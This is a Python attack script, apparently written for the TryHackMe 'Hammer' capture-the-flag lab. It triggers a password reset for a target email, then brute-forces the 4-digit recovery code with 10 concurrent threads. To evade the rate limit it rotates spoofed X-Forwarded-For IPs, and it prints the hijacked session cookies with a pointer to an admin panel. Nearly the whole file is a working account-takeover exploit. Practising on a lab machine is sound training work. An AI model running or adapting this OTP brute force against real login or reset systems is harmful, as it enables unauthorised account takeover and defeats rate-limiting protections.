#!/usr/bin/env python3
import requests
import threading
from concurrent.futures import ThreadPoolExecutor
import time

machine_ip = "10.10.234.16"

RESET_URL = f"http://{machine_ip}:1337/reset_password.php"
TARGET_EMAIL = "tester@hammer.thm"

# Known failure responses
FAILURE_STRINGS = [
    "Invalid or expired recovery code!",
    "Rate limit exceeded. Please try again later."
]

BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/201001 Firefox/102.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": f"http://{machine_ip}:1337",
    "Connection": "close",
    "Referer": RESET_URL,
}

# Global variables for thread coordination
success_event = threading.Event()
successful_session = None
successful_otp = None
lock = threading.Lock()

def request_reset(session):
    """Trigger reset request for the target email (refresh OTP)."""
    data = {"email": TARGET_EMAIL}
    return session.post(RESET_URL, data=data, headers=BASE_HEADERS, allow_redirects=False)

def submit_otp(session, otp, ip):
    """Submit OTP with a spoofed X-Forwarded-For IP."""
    headers = BASE_HEADERS.copy()
    headers["X-Forwarded-For"] = ip
    data = {"recovery_code": otp, "s": "155"}
    return session.post(RESET_URL, data=data, headers=headers, allow_redirects=True)

def is_failure(resp):
    return any(marker in resp.text for marker in FAILURE_STRINGS)

def worker_thread(shared_session, start_range, end_range, thread_id):
    """Worker function for each thread to brute force a range of OTPs using the SAME session."""
    global successful_session, successful_otp
    
    print(f"[*] Thread {thread_id} starting: range {start_range:04d}-{end_range:04d}")
    
    for i in range(start_range, end_range + 1):
        # Check if another thread found the OTP
        if success_event.is_set():
            print(f"[*] Thread {thread_id} terminating - success found by another thread")
            return
        
        otp = f"{i:04d}"
        # Use thread_id and counter for IP rotation
        fake_ip = f"127.{thread_id}.{i//255}.{i % 255}"
        
        try:
            # Use the SHARED session that already has the OTP generated
            resp = submit_otp(shared_session, otp, fake_ip)
            
            if not is_failure(resp):
                # Success! Set the global variables safely
                with lock:
                    if not success_event.is_set():  # Double-check
                        successful_session = shared_session
                        successful_otp = otp
                        success_event.set()  # Signal all other threads to stop
                        print(f"[!!!] SUCCESS with OTP={otp}, IP={fake_ip} (Thread {thread_id})")
                        print(f"[+] Response preview: {resp.text[:200]}")
                return
            else:
                print(f"[-] Thread {thread_id}: Tried {otp} (IP={fake_ip})")
                
        except requests.exceptions.RequestException as e:
            print(f"[!] Thread {thread_id}: Request failed for OTP {otp}: {e}")
            continue
    
    print(f"[*] Thread {thread_id} finished its range without finding OTP")

def concurrent_brute_force():
    """Main function to coordinate concurrent brute force attack."""
    global successful_session, successful_otp
    
    # Reset global state
    success_event.clear()
    successful_session = None
    successful_otp = None
    
    # Create ONE session and generate ONE OTP
    print("[*] Creating session and requesting password reset...")
    shared_session = requests.Session()
    reset_response = request_reset(shared_session)
    print(f"[+] Password reset requested. Response: {reset_response.status_code}")
    print("[+] ONE OTP has been generated - all threads will brute force this same OTP")
    
    # Define ranges for each thread (0000-9999 split into 10 threads)
    threads_count = 10
    range_size = 1000  # 10000 / 10
    
    print(f"[*] Starting concurrent brute force with {threads_count} threads")
    print(f"[*] Each thread will handle {range_size} OTPs using the SAME session")
    
    start_time = time.time()
    
    # Use ThreadPoolExecutor for better thread management
    with ThreadPoolExecutor(max_workers=threads_count) as executor:
        futures = []
        
        # Submit all thread tasks - all using the SAME session
        for i in range(threads_count):
            start_range = i * range_size
            end_range = start_range + range_size - 1
            
            # Pass the SHARED session to each thread
            future = executor.submit(worker_thread, shared_session, start_range, end_range, i + 1)
            futures.append(future)
        
        # Wait for either success or all threads to complete
        while not success_event.is_set():
            time.sleep(0.1)  # Check every 100ms
            
            # Check if all threads are done
            if all(future.done() for future in futures):
                break
        
        # If success found, signal threads to terminate
        if success_event.is_set():
            print("[*] Success found! Signaling all threads to terminate...")
    
    end_time = time.time()
    elapsed_time = end_time - start_time
    
    print(f"[*] Total execution time: {elapsed_time:.2f} seconds")
    
    if successful_session and successful_otp:
        print(f"[+] SUCCESS! OTP found: {successful_otp}")
        print(f"[+] Session with PHPSESSID is ready for use")
        return successful_session
    else:
        print("[-] No valid OTP found in any thread")
        return None

if __name__ == "__main__":
    print("[*] Starting Hammer THM lab - Concurrent OTP Brute Force")
    session = concurrent_brute_force()
    
    if session:
        print("[+] SUCCESS! You can now use the returned session to continue")
        print(f"[+] Session cookies: {dict(session.cookies)}")
        # You can continue using this session for further requests
        # For example: response = session.get(f"http://{machine_ip}:1337/admin_panel.php")
    else:
        print("[-] Attack failed - no valid OTP found")
